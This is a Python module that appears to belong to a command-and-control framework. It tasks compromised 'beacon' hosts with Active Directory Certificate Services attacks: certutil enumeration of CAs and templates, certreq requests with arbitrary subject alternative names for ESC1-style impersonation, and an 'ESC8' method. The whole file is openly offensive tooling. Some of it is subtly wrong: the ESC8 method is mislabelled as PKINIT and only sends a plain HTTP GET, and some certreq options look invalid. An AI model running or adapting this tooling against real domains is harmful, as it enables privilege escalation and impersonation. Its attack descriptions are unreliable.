"""
AD CS Attack — Active Directory Certificate Services attacks
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class ADCSAttack:
    """
    AD CS attack module
    
    Methods:
    - Enumerate AD CS
    - Request certificates
    - ESC1, ESC2, ESC3, ESC8 attacks
    - PKINIT
    """
    
    @staticmethod
    def enumerate(implant_id: str, domain: str = "") -> Optional[int]:
        """
        Enumerate AD CS servers
        
        Args:
            implant_id: Beacon ID
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if domain:
            return manager.add_task(
                implant_id,
                f'certutil -domain {domain} -config - -ping'
            )
        else:
            return manager.add_task(
                implant_id,
                'certutil -config - -ping'
            )
    
    @staticmethod
    def find_ca(implant_id: str, domain: str = "") -> Optional[int]:
        """
        Find CA servers
        
        Args:
            implant_id: Beacon ID
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if domain:
            return manager.add_task(
                implant_id,
                f'certutil -domain {domain} -CA'
            )
        else:
            return manager.add_task(
                implant_id,
                'certutil -CA'
            )
    
    @staticmethod
    def request_certificate(implant_id: str, template: str, ca: str,
                            subject: str = "", san: str = "") -> Optional[int]:
        """
        Request a certificate from AD CS
        
        Args:
            implant_id: Beacon ID
            template: Certificate template
            ca: CA server
            subject: Subject name
            san: Subject Alternative Name
            
        Returns:
            Task ID or None
        """
        cmd = f'certreq -new -config "{ca}" -attrib "CertificateTemplate:{template}"'
        if subject:
            cmd += f' -subject "{subject}"'
        if san:
            cmd += f' -attrib "san:dns={san}"'
        return manager.add_task(implant_id, cmd)
    
    @staticmethod
    def request_user_certificate(implant_id: str, username: str, ca: str) -> Optional[int]:
        """
        Request a user certificate
        
        Args:
            implant_id: Beacon ID
            username: Username
            ca: CA server
            
        Returns:
            Task ID or None
        """
        return ADCSAttack.request_certificate(
            implant_id, "User", ca, f"CN={username}"
        )
    
    @staticmethod
    def request_machine_certificate(implant_id: str, computer_name: str, ca: str) -> Optional[int]:
        """
        Request a machine certificate
        
        Args:
            implant_id: Beacon ID
            computer_name: Computer name
            ca: CA server
            
        Returns:
            Task ID or None
        """
        return ADCSAttack.request_certificate(
            implant_id, "Machine", ca, f"CN={computer_name}"
        )
    
    @staticmethod
    def request_esc1(implant_id: str, ca: str, template: str = "User",
                     subject: str = "", san: str = "") -> Optional[int]:
        """
        ESC1 attack: Request a certificate with CA privilege
            
        Args:
            implant_id: Beacon ID
            ca: CA server
            template: Template name
            subject: Subject name
            san: Subject Alternative Name
            
        Returns:
            Task ID or None
        """
        return ADCSAttack.request_certificate(
            implant_id, template, ca, subject, san
        )
    
    @staticmethod
    def request_esc8(implant_id: str, target: str) -> Optional[int]:
        """
        ESC8 attack: PKINIT to domain controller
            
        Args:
            implant_id: Beacon ID
            target: Domain controller
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'python3 -c "import requests; requests.get(\'http://{target}/certsrv/certfnsh.asp\')"'
        )
    
    @staticmethod
    def get_certificate_from_ca(implant_id: str, ca: str, request_file: str, output_file: str) -> Optional[int]:
        """
        Get certificate from CA
        
        Args:
            implant_id: Beacon ID
            ca: CA server
            request_file: Request file path
            output_file: Output file path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'certreq -config "{ca}" -retrieve -f {request_file} {output_file}'
        )
    
    @staticmethod
    def enumerate_templates(implant_id: str, ca: str) -> Optional[int]:
        """
        Enumerate certificate templates
        
        Args:
            implant_id: Beacon ID
            ca: CA server
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'certutil -config "{ca}" -template'
        )
